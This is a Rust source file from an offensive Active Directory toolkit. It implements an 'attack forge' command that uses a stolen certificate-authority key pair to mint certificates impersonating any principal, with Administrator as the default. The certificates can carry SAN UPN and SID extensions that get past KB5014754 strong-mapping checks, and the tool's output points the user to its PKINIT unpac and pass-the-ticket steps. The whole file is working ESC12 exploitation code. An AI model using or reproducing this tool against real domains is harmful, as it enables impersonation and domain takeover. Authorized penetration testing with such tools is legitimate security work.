//! **WS-ESC12-FORGE.** `attack forge` — offline certificate minting from a CA key pair.
//!
//! The ESC12 follow-through (equivalent to `certipy forge`): given a CA certificate + CA private
//! key already recovered from the CA host, produce a leaf certificate for a chosen principal,
//! signed by the CA key. Fully offline — nothing touches the wire. The resulting cert + key feed
//! `attack unpac` / `attack ptt`. Authorized-engagement use only.

use crate::ui;
use anyhow::{Context, Result};
use clap::Parser;

#[derive(Parser)]
pub(crate) struct ForgeArgs {
    /// Path to the CA certificate (DER, or PEM `CERTIFICATE`) — its Subject becomes the leaf's
    /// Issuer and its Validity window is copied.
    #[arg(long)]
    pub ca_cert: String,
    /// Path to the CA RSA private key (PKCS#8 or PKCS#1 PEM) used to sign the leaf.
    #[arg(long)]
    pub ca_key: String,
    /// UPN placed in the SAN, e.g. Administrator@corp.local. Also seeds the subject CN when
    /// `--subject` is omitted.
    #[arg(long)]
    pub upn: Option<String>,
    /// Subject CN of the leaf [default: the UPN's local part, else "Administrator"].
    #[arg(long)]
    pub subject: Option<String>,
    /// Target objectSid (e.g. S-1-5-21-…-500) for the KB5014754 strong-mapping extension.
    #[arg(long)]
    pub sid: Option<String>,
    /// Output path for the leaf cert (DER); the private key is written alongside as .key.pem.
    #[arg(long, default_value = "forged.crt")]
    pub out: String,
}

/// **WS-ESC12-FORGE.** Build and sign a leaf certificate from a supplied CA key pair, then write
/// the cert (DER) + its private key (PEM).
pub(crate) async fn forge(a: ForgeArgs) -> Result<()> {
    let ca_cert =
        std::fs::read(&a.ca_cert).with_context(|| format!("read --ca-cert {}", a.ca_cert))?;
    let ca_key_pem = std::fs::read_to_string(&a.ca_key)
        .with_context(|| format!("read --ca-key {}", a.ca_key))?;

    let subject = a
        .subject
        .clone()
        .or_else(|| {
            a.upn
                .as_deref()
                .and_then(|u| u.split('@').next())
                .map(str::to_string)
        })
        .unwrap_or_else(|| "Administrator".to_string());

    let params = adhammer_kerberos::forge::ForgeParams {
        subject_cn: &subject,
        upn: a.upn.as_deref(),
        sid: a.sid.as_deref(),
    };
    let forged = adhammer_kerberos::forge::forge_cert(&ca_cert, &ca_key_pem, &params)
        .context("forge certificate")?;

    let key_path = format!("{}.key.pem", a.out);
    adhammer_core::write_secret_artifact(
        std::path::Path::new(&key_path),
        adhammer_core::SecretArtifact::PrivateKey,
        forged.key_pem.as_bytes(),
    )?;
    std::fs::write(&a.out, &forged.cert_der)?;

    let san_note = a
        .upn
        .as_deref()
        .map(|u| format!(", SAN upn={u}"))
        .unwrap_or_default();
    let sid_note = a
        .sid
        .as_deref()
        .map(|s| format!(", SID-ext={s}"))
        .unwrap_or_default();
    ui::ok(&format!(
        "forged cert → {} ({} bytes), key → {} (subject CN={subject}{san_note}{sid_note})",
        a.out,
        forged.cert_der.len(),
        key_path,
    ));
    if a.sid.is_none() {
        ui::note(
            "    no --sid: against a KB5014754 Full-Enforcement KDC, PKINIT needs the SID extension; \
             pass --sid <objectSid> if PKINIT returns error_code 66.",
        );
    }
    ui::note(&format!(
        "    next: attack unpac --cert {} --key {} (PKINIT → recover identity)",
        a.out, key_path
    ));
    Ok(())
}
